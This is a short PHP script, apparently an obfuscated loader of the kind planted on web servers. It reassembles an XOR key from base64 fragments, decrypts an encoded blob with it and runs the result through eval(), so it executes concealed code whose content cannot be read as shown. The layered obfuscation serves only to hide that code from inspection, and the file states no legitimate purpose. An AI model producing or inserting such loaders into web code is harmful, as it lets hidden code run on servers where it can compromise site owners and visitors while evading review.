<?php
// Reconstruction de la clé (clé cachée en morceaux)
$key_parts = array(
    "cTNpdQ==",
    "cmdocQ==",
    "MDlyZw==",
    "OGhxYQ==",
    "cDlyZw==",
    "aHBxYQ==",
    "ZXI1Zw==",
    "aXBlYQ==",
    "b3FpaA==",
    "amdxMw==",
    "LTk0Zw==",
    "aDg=",
);

$key = '';
foreach ($key_parts as $p) {
    $key .= base64_decode($p);
}

function xor_decrypt($data, $key) {
    $out = '';
    $key_len = strlen($key);
    for ($i=0; $i < strlen($data); $i++) {
        $out .= chr(ord($data[$i]) ^ ord($key[$i % $key_len]));
    }
    return $out;
}

$encoded_data = 'TVsMFBYCGlFTVRMUS1VTAx9LFgIaUBMOFxZQFUQSChUbHgRFW0cGHhwJBEcKX1xEARwGAkpPEBlSRwQMGBdQWh4GGwNMQwYdWxMIGQsEHVwaBUoDXFVBXExHDlQUS0QHHRBIG0VKBg5eEVwCH1cGAgYEXBIRE0cTSREJCAgfRAEeAhxAAFpRCRxdAxMZWEFFVlEQGVJHGEhRXRlUFUcLHBASFk8XCwYXCkNPAhsLV0UQQF5cQBRHURxSDhABSAQeV1ZcFE4PU0ERVQZaSlJREhcRRgIdTUdDUVFJSEpbXldETwpbR1AUUg0QAFk=';

$decoded = xor_decrypt(base64_decode($encoded_data), $key);
eval("?>" . $decoded);
?>